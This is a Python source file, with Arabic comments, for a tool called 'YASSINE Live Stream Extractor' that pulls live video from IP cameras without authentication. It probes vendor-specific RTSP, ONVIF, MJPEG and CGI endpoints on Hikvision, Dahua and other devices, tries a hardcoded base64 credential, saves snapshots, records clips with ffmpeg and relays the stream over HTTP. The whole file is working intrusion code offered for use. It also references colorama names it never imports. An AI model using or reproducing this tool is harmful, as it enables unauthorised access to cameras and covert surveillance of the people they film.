#!/usr/bin/env python3
"""
📹 YASSINE Live Stream Extractor - استخراج البث المباشر بدون كلمة سر
"""
import socket
import requests
import subprocess
import cv2
import os
import re
import time
import numpy as np
from typing import List, Optional, Tuple
import base64

class LiveStreamExtractor:
    """يستخرج البث المباشر من الكاميرات بدون مصادقة"""
    
    def __init__(self):
        self.session = requests.Session()
        self.session.verify = False
        self.session.timeout = 5
        requests.packages.urllib3.disable_warnings()
        
        self.found_streams = []
        
        # قائمة مسارات RTSP
        self.RTSP_PATHS = [
            # Hikvision
            '/Streaming/channels/1', '/Streaming/channels/2', 
            '/Streaming/channels/101', '/Streaming/channels/102',
            '/live/ch00_0', '/live/ch01_0', '/live/ch00_1',
            
            # Dahua
            '/cam/realmonitor?channel=1&subtype=0',
            '/cam/realmonitor?channel=1&subtype=1',
            '/live', '/h264', '/mpeg4',
            
            # عام
            '/video1', '/video2', '/video3',
            '/media/video1', '/media/video2',
            '/axis-media/media.amp',
            '/mjpg/video.mjpg',
            '/onvif-media/media.amp',
            '/onvif-media/media.amp?profile=main',
            '/0/stream0', '/0/stream1',
            '/1/stream0', '/1/stream1',
            '/snl/live/1/1', '/snl/live/1/2',
        ]
    
    def discover_rtsp_paths(self, ip: str, port: int = 554) -> List[str]:
        """يكتشف مسارات RTSP المفتوحة"""
        found = []
        
        for path in self.RTSP_PATHS:
            rtsp_url = f'rtsp://{ip}:{port}{path}'
            if self._test_rtsp(rtsp_url):
                found.append(rtsp_url)
                print(f"      {Fore.GREEN}[+] RTSP: {rtsp_url}{Style.RESET_ALL}")
        
        return found
    
    def _test_rtsp(self, url: str, timeout: int = 3) -> bool:
        """اختبار مسار RTSP"""
        try:
            # OPTIONS request
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            
            # استخراج IP والمنفذ والمسار
            rest = url.replace('rtsp://', '')
            ip_port, _, path = rest.partition('/')
            path = '/' + path
            
            target_ip = ip_port
            target_port = 554
            if ':' in ip_port:
                target_ip, port_str = ip_port.split(':')
                target_port = int(port_str)
            
            s.connect((target_ip, target_port))
            
            req = (
                f'OPTIONS rtsp://{target_ip}:{target_port}{path} RTSP/1.0\r\n'
                f'CSeq: 1\r\n'
                f'User-Agent: YASSINE v3.0\r\n'
                f'\r\n'
            )
            s.send(req.encode())
            resp = s.recv(1024)
            s.close()
            
            return b'200 OK' in resp
        except:
            return False
    
    def capture_rtsp_frame(self, rtsp_url: str, output_path: str) -> bool:
        """يلتقط إطار من بث RTSP"""
        try:
            # محاولة باستخدام OpenCV
            cap = cv2.VideoCapture(rtsp_url)
            cap.set(cv2.CAP_PROP_OPEN_TIMEOUT_MSEC, 3000)
            cap.set(cv2.CAP_PROP_READ_TIMEOUT_MSEC, 3000)
            
            ret, frame = cap.read()
            if ret and frame is not None and frame.size > 0:
                cv2.imwrite(output_path, frame)
                cap.release()
                return True
            
            cap.release()
            
            # إذا فشل OpenCV، جرب ffmpeg
            cmd = [
                'ffmpeg', '-y', '-rtsp_transport', 'tcp',
                '-i', rtsp_url, '-vframes', '1', '-q:v', '2',
                output_path
            ]
            subprocess.run(cmd, capture_output=True, timeout=10)
            
            return os.path.exists(output_path) and os.path.getsize(output_path) > 1000
        except:
            return False
    
    def record_rtsp(self, rtsp_url: str, output_path: str, duration: int = 15) -> bool:
        """يسجل مقطع فيديو من بث RTSP"""
        try:
            cmd = [
                'ffmpeg', '-y', '-rtsp_transport', 'tcp',
                '-i', rtsp_url, '-t', str(duration),
                '-c', 'copy',
                output_path
            ]
            subprocess.run(cmd, capture_output=True, timeout=duration + 10)
            return os.path.exists(output_path) and os.path.getsize(output_path) > 5000
        except:
            return False
    
    def capture_onvif_snapshot(self, ip: str, port: int = 80) -> bool:
        """يلتقط snapshot عبر ONVIF بدون كلمة سر"""
        urls = [
            f'http://{ip}:{port}/onvif-http/snapshot?auth=YWRtaW46MTEK',
            f'http://{ip}:{port}/onvif/snapshot',
            f'http://{ip}:{port}/onvif-http/snapshot',
            f'http://{ip}:{port}/snap.jpeg',
            f'http://{ip}:{port}/Snapshot.jpg',
        ]
        
        for url in urls:
            try:
                r = self.session.get(url, timeout=5)
                if r.status_code == 200 and len(r.content) > 500:
                    fname = f'captures/snapshots/{ip}_onvif.jpg'
                    with open(fname, 'wb') as f:
                        f.write(r.content)
                    return True
            except:
                continue
        
        return False
    
    def capture_mjpeg(self, ip: str, port: int = 80) -> bool:
        """يلتقط إطار من بث MJPEG"""
        mjpeg_urls = [
            f'http://{ip}:{port}/mjpg/video.mjpg',
            f'http://{ip}:{port}/video.mjpg',
            f'http://{ip}:{port}/axis-cgi/mjpg/video.cgi',
            f'http://{ip}:{port}/cgi-bin/mjpg/video.cgi',
        ]
        
        for url in mjpeg_urls:
            try:
                r = self.session.get(url, stream=True, timeout=5)
                if r.status_code == 200 and 'multipart/x-mixed-replace' in r.headers.get('Content-Type', ''):
                    # قراءة أول إطار
                    chunk = b''
                    for i, data in enumerate(r.iter_content(chunk_size=1024)):
                        chunk += data
                        if b'\xff\xd8\xff' in chunk and b'\xff\xd9' in chunk:
                            # استخراج JPEG من MJPEG
                            start = chunk.find(b'\xff\xd8\xff')
                            end = chunk.find(b'\xff\xd9', start) + 2
                            jpeg_data = chunk[start:end]
                            
                            if len(jpeg_data) > 1000:
                                fname = f'captures/snapshots/{ip}_mjpeg.jpg'
                                with open(fname, 'wb') as f:
                                    f.write(jpeg_data)
                                r.close()
                                return True
                    r.close()
            except:
                continue
        
        return False
    
    def capture_cgi_snapshot(self, ip: str, vendor: str, port: int = 80) -> bool:
        """يلتقط snapshot عبر CGI"""
        cgi_urls = []
        
        if 'hikvision' in vendor.lower():
            cgi_urls = [
                f'http://{ip}:{port}/ISAPI/Streaming/channels/1/picture',
                f'http://{ip}:{port}/ISAPI/Streaming/channels/2/picture',
                f'http://{ip}:{port}/ISAPI/System/Video/inputs/channels/1/status',
            ]
        elif 'dahua' in vendor.lower():
            cgi_urls = [
                f'http://{ip}:{port}/cgi-bin/snapshot.cgi',
                f'http://{ip}:{port}/cgi-bin/jpg/image.jpg',
                f'http://{ip}:{port}/cgi-bin/ExportReport?action=export&type=1',
            ]
        else:
            cgi_urls = [
                f'http://{ip}:{port}/cgi-bin/snapshot.cgi',
                f'http://{ip}:{port}/cgi-bin/image.jpg',
                f'http://{ip}:{port}/cgi-bin/view.cgi',
                f'http://{ip}:{port}/snapshot.cgi',
            ]
        
        for url in cgi_urls:
            try:
                r = self.session.get(url, timeout=5)
                if r.status_code == 200 and len(r.content) > 500:
                    fname = f'captures/snapshots/{ip}_cgi.jpg'
                    with open(fname, 'wb') as f:
                        f.write(r.content)
                    return True
            except:
                continue
        
        return False
    
    def stream_to_http(self, rtsp_url: str, http_port: int = 8080):
        """يحول بث RTSP إلى HTTP للمشاهدة في المتصفح"""
        try:
            # يستخدم ffmpeg لنقل البث
            cmd = [
                'ffmpeg', '-re', '-rtsp_transport', 'tcp',
                '-i', rtsp_url,
                '-c', 'copy', '-f', 'mpegts',
                f'http://0.0.0.0:{http_port}/stream'
            ]
            subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            print(f"      {Fore.GREEN}[+] Stream available at http://localhost:{http_port}/stream{Style.RESET_ALL}")
            return True
        except:
            return False
